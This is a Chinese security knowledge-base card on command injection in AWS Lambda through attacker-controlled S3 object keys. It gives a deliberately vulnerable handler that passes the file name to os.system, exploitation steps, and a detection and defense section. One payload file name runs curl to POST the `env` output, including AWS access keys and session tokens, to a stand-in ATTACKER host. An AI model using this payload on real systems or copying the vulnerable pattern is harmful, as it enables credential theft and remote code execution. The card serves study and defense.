---
id: cloud-serverless-lambda-s3-event-key-command-injection
title: AWS Lambda S3 触发器事件注入：可控 object key 进入 os.system，上传特殊文件名即执行命令
type: scenario
domain: cloud
path: cloud/serverless
technique: lambda-s3-event-key-command-injection
aliases:
- Lambda 事件注入
- S3 object key 命令注入
- serverless 事件注入
- Lambda os.system getshell
- S3 触发器命令执行
- 文件名当命令执行
tags:
- cloud
- aws
- lambda
- serverless
- s3
- event-injection
- command-injection
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:22:44+08:00'
  notes: 已对照原文与61张截图核对：S3 ObjectCreated 事件 Records[].s3.object.key 可控、split/rsplit 取文件名拼 os.system、whoami.jpeg→日志回显 sbx_user1051(img14)、反引号 env 外带(img17/56)、反向 shell 连接到达后超时(img16) 均与原文一致；卡片保留原文 except Except 笔误并注明应为 Exception，处理正确。原文为 AWS 托管服务无版本字段，未设 affected_versions。dedup 除自比对均 new，dup-scan 无涉及 pair。未复跑
---

## 一句话结论

Lambda 的 S3 触发器会把用户可控的对象 key（上传文件名）放进事件 JSON 传给函数；若函数把该字段拼进 `os.system` 等 Shell 执行点，攻击者只要向触发桶上传一个「文件名就是命令」的对象（如 `whoami.jpeg`、`` curl -X POST -d `env` vps:80.jpeg ``），即可在 Lambda 执行环境中执行任意命令——这是 Serverless 场景典型的「事件数据注入」，攻击面来自对象存储的上传权限而非 HTTP 参数。

## 原理

- S3 的 `ObjectCreated` 事件由 AWS 构造为 `Records[].s3.object.key` 等字段交给 Lambda；`key` 完全由上传方决定（可含空格、引号、反引号、命令分隔符）。事件里的 bucket、region、size 等字段同样由攻击者间接触发。
- 脆弱函数形态（测试用例）：
  `getObjectName = i['s3']['object']['key']; getSplitObjectName = getObjectName.rsplit('.', 1); os.system(getSplitObjectName[0])`。
  `rsplit('.', 1)` 只取最后一个点之前的整段作为命令，因此文件名 `whoami.jpeg` 会执行 `whoami`；含空格/反引号的文件名会作为整条 Shell 命令交给 `/bin/sh`。
- 为什么成立：Lambda 事件是「不可信输入」但常被开发者当作可信元数据直接拼接；对象 key 由存储服务透传，不经过应用层的参数校验/WAF。与 HTTP 注入一样，根因是字符串拼接进解释器（这里是 Shell）。
- 执行回显：函数以 `sbx_user1051` 等沙箱用户运行，命令输出写入 CloudWatch Logs；在拿不到日志的情况下可用出网 HTTP/DNS 外带（如文件名中使用反引号执行 `env`/`curl`）。测试环境 Lambda 内反向 Shell 连接会到达监听端但会话自动断开，HTTP 外带更可靠。
- 攻击前提是能向触发桶写入对象：公开写桶、应用提供的上传功能（头像/附件）、预签名 URL 或已泄露的 S3 凭证；没有写权限时无法投递事件。

## 触发条件

- Lambda 由 S3 `ObjectCreated` 等事件触发，且函数把 `Records[].s3.object.key`（或事件中其他可控字段）拼进 `os.system`/`subprocess(shell=True)`/命令字符串。
- 攻击者可向该桶写入对象（应用上传功能、公开写、预签名或凭证）。
- Lambda 允许出网到攻击者（HTTP/DNS）或攻击者可读取 CloudWatch 日志，用于确认执行。
- 函数未被输入白名单/转义保护；上传后端未重命名对象。

## 利用步骤

1. 确认触发关系：正常上传一个对象，在 CloudWatch 日志中观察事件 JSON 的 `Records[].s3.object.key` 是否原样出现；结合业务上传点判断 key 是否可控。
2. 用无害命令验证：上传文件名为 `whoami.jpeg`（或用控制台「测试事件」把 key 改为 `whoami.jpeg`），日志出现 `sbx_user1051` 即命令执行。
3. 环境变量外带：上传文件名为 `` curl -X POST -d `env` ATTACKER:80.jpeg ``（反引号由 Shell 展开），在攻击者监听端收到含 `AWS_ACCESS_KEY_ID`/`AWS_SESSION_TOKEN` 的 POST 请求。
4. 需交互/反弹时：文件名放 `bash -c ...` 或 `curl` 外带命令；反向 Shell 在 Lambda 内可能不可用，优先 HTTP/DNS 外带。
5. 清理测试对象，避免在桶中留下恶意 key。

## PoC

```python
# 脆弱 Lambda（测试用例）
import json
import os

def lambda_handler(event, context):
    try:
        for i in event['Records']:
            getObjectName = i['s3']['object']['key']
            getSplitObjectName = getObjectName.rsplit('.', 1)
            os.system(getSplitObjectName[0])
    except Except as e:   # 原文示例笔误，实际应为 Exception
        print(e)
```

```text
# 触发事件（节选）
{"Records":[{"eventSource":"aws:s3","eventName":"ObjectCreated:Put",
 "s3":{"bucket":{"name":"<bucket>"},
       "object":{"key":"whoami.jpeg","size":107849}}}]}
```

```text
# 上传对象名即命令
whoami.jpeg                                    -> 执行 whoami，日志回显 sbx_user1051
curl -X POST -d `env` ATTACKER:80.jpeg         -> 反引号展开 env，POST 到攻击者
```

测试在 AWS Lambda（Python 3.7，默认角色）上完成，CloudWatch 日志与攻击者监听截图验证；未在本机复跑。

## 变体与关联

- 事件源变体：SQS 消息属性 → Lambda 拼 SQL 的二次注入见 [[cloud-serverless-sqs-lambda-second-order-sqli]]；同理可测 SNS、DynamoDB Streams、API Gateway 事件中的可控字段。
- 对象内容（而非文件名）进入命令/模板/反序列化同样危险；上传功能是否重命名、桶是否公开写是前置条件。
- 命令执行后的凭证利用见 [[cloud-cloud-iam-lambda-runtime-temp-credential-ec2-ssm]]；VPC 内横向见 [[cloud-serverless-lambda-vpc-internal-scan]]。
- 边界：函数对 key 做白名单/转义、上传后端强制重命名、桶不可写时无法投递；仅触发 Lambda 但无命令拼接时无危害。

## 检测与防御

- 代码：把事件字段当作不可信输入，禁止拼接进 Shell；用参数化 API（如 `subprocess.run([...])`）并对 key 做正则白名单，必要时使用库函数而非 shell。
- 架构：上传对象由应用重命名为固定格式（UUID+白名单后缀），桶禁止公开写与匿名 List，上传 API 校验内容与大小。
- 检测：CloudWatch 日志中出现 `sbx_user` 执行异常命令、对象 key 含空格/反引号/`;`/`$()`/重定向等 Shell 元字符；同一桶短时间内出现命令样式的 key；Lambda 进程异常外连。
